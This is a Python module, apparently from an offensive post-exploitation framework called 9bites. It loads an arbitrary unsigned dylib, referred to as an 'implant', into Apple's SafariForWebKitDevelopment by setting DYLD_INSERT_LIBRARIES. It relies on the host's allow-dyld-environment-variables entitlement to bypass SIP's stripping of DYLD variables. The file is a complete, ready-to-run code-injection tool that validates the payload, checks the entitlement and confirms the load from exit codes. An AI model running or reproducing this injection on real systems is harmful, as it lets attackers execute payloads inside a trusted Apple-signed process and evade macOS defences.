#!/usr/bin/env python3
"""Load a dylib into SafariForWebKitDevelopment.

SafariForWebKitDevelopment (Preboot Cryptex) carries `com.apple.security.cs.allow-dyld-environment-variables`
to true, which overrides the DYLD_* stripping that SIP protected paths normally
cause. So `DYLD_INSERT_LIBRARIES=<dylib> SafariForWebKitDevelopment` makes the
host dlopen() an arbitrary unsigned dylib at startup. The dylib's constructors
run inside the host process. The dylib should call exit() in its constructor to
stop the host right after the load (otherwise the app may actually launch until
the timeout).

Run directly:
    python3 modules/post/migrate/safari_for_webkit_development.py /tmp/implant.dylib

Run via framework:
    python3 9bites_framework.py run post/migrate/safari_for_webkit_development dylib=/tmp/implant.dylib

Call from a module:
    from ninebites import run_module
    run_module("post/migrate/safari_for_webkit_development", dylib="/tmp/implant.dylib")
"""

import os
import stat
import subprocess
import sys

sys.path.insert(
    0,
    os.path.join(os.path.dirname(os.path.abspath(__file__)),
                 "..", "..", "..", "lib"),
)
sys.dont_write_bytecode = True

from ninebites import (
    CODESIGN,
    SAFARI_WEBKIT_DEV,
    log_info,
    log_success,
    log_warning,
    module_output,
)

NAME = "safari_for_webkit_development"
DESCRIPTION = "Load `dylib` into SafariForWebKitDevelopment via env."
AUTHOR = "Frederick Kaludis (@Coiffeur0x90)"

TIMEOUT = 15  # if the payload does not exit, the app may launch until this
MACHO_MAGICS = (
    b"\xca\xfe\xba\xbe", b"\xca\xfe\xba\xbf",  # fat
    b"\xfe\xed\xfa\xce", b"\xfe\xed\xfa\xcf",  # 32-bit
    b"\xce\xfa\xed\xfe", b"\xcf\xfa\xed\xfe",  # 64-bit
)
ALLOW_DYLD_ENV_ENTITLEMENT = (
    "com.apple.security.cs.allow-dyld-environment-variables"
)


def _check_dylib(dylib):
    raw = str(dylib).strip()
    if len(raw) >= 2 and raw[0] == raw[-1] and raw[0] in "\"'":
        raw = raw[1:-1]  # defensive: strip leftover matching quotes
    if not raw:
        raise ValueError("dylib is required, e.g. dylib=/tmp/implant.dylib")
    try:
        path = os.path.realpath(raw)
    except (TypeError, ValueError, OSError) as e:
        raise ValueError(f"invalid dylib path {raw!r}: {e}")
    try:
        info = os.lstat(path)
    except OSError:
        raise ValueError(f"dylib not found: {raw}")
    if not stat.S_ISREG(info.st_mode):
        raise ValueError(f"dylib is not a regular file: {path}")
    try:
        with open(path, "rb") as handle:
            head = handle.read(4)
    except OSError as e:
        raise ValueError(f"dylib is not readable: {e}")
    if head not in MACHO_MAGICS:
        raise ValueError(f"dylib is not a Mach-O image: {path}")
    return path


def _allows_dyld_env(binary):
    """Check the target carries allow-dyld-environment-variables=true."""
    try:
        proc = subprocess.run(
            [CODESIGN, "-d", "--entitlements", ":-", binary],
            capture_output=True,
            text=True,
            timeout=30,
            check=False,
        )
    except (OSError, subprocess.TimeoutExpired):
        return None
    text = proc.stdout + proc.stderr
    if ALLOW_DYLD_ENV_ENTITLEMENT not in text:
        return False
    # crude but sufficient: the key must be followed by <true/>
    idx = text.find(ALLOW_DYLD_ENV_ENTITLEMENT)
    return "<true/>" in text[idx:idx + 200]


@module_output(NAME)
def run(dylib=""):
    try:
        path = _check_dylib(dylib)
    except ValueError as e:
        log_warning(f"SafariForWebKitDevelopment dylib: {e}")
        return {"ok": False, "error": str(e)}

    if not os.path.isfile(SAFARI_WEBKIT_DEV) or not os.access(
        SAFARI_WEBKIT_DEV, os.X_OK
    ):
        error = f"target is not available at {SAFARI_WEBKIT_DEV}"
        log_warning(f"SafariForWebKitDevelopment dylib: {error}")
        return {"ok": False, "error": error}

    allows = _allows_dyld_env(SAFARI_WEBKIT_DEV)
    if allows is False:
        log_warning(
            "SafariForWebKitDevelopment dylib: target does not carry "
            f"{ALLOW_DYLD_ENV_ENTITLEMENT}=true. dyld will likely strip "
            "DYLD_INSERT_LIBRARIES"
        )

    log_info(f"SafariForWebKitDevelopment dylib: DYLD_INSERT_LIBRARIES={path}")
    env = dict(os.environ)
    env["DYLD_INSERT_LIBRARIES"] = path
    try:
        proc = subprocess.run(
            [SAFARI_WEBKIT_DEV],
            stdin=subprocess.DEVNULL,
            capture_output=True,
            text=True,
            timeout=TIMEOUT,
            check=False,
            env=env,
        )
    except subprocess.TimeoutExpired:
        # The dylib loaded (or the app launched); the constructor did not
        # exit, so the host ran until the timeout.
        log_success(
            f"SafariForWebKitDevelopment dylib: {path} was inserted. Host "
            f"ran until the {TIMEOUT}s timeout (constructor did not exit)"
        )
        return {
            "ok": True,
            "dylib": path,
            "target": SAFARI_WEBKIT_DEV,
            "dylib_loaded": True,
            "returncode": None,
            "note": "host hit the timeout; payload constructor did not exit",
        }
    except OSError as e:
        log_warning(f"SafariForWebKitDevelopment dylib: {e}")
        return {"ok": False, "dylib": path, "error": str(e)}

    output = (proc.stderr or "") + (proc.stdout or "")
    # If the payload's constructor called exit(N), the host exits with N
    # right after the dlopen. A signal exit means the host died after the
    # load. rc 255/1 without output is the host's own failure, no load.
    loaded = (
        proc.returncode == 0
        or proc.returncode < 0
        or proc.returncode not in (1, 255)
    )
    result = {
        "ok": loaded,
        "dylib": path,
        "target": SAFARI_WEBKIT_DEV,
        "dylib_loaded": loaded,
        "returncode": proc.returncode,
        "output": proc.stdout,
        "stderr": proc.stderr,
    }
    if loaded:
        if 0 < proc.returncode < 255 and proc.returncode != 1:
            log_success(
                f"SafariForWebKitDevelopment dylib: {path} loaded into "
                f"{SAFARI_WEBKIT_DEV}. Payload constructor exited the "
                f"host with code {proc.returncode}"
            )
            result["note"] = (
                "dylib constructor called exit(); host stopped right "
                "after the dylib was loaded"
            )
        elif proc.returncode < 0:
            log_success(
                f"SafariForWebKitDevelopment dylib: {path} was loaded. "
                f"host died with signal {-proc.returncode} after the load"
            )
            result["note"] = (
                "target terminated by signal after the dylib load; "
                "payload constructors executed"
            )
        else:
            log_success(
                f"SafariForWebKitDevelopment dylib: {path} loaded into "
                f"{SAFARI_WEBKIT_DEV}"
            )
    else:
        log_warning(
            f"SafariForWebKitDevelopment dylib: host did not load {path}: "
            f"{output.strip()}"
        )
        result["error"] = output.strip() or f"exit status {proc.returncode}"
    return result


if __name__ == "__main__":
    run(dylib=sys.argv[1] if len(sys.argv) > 1 else "")
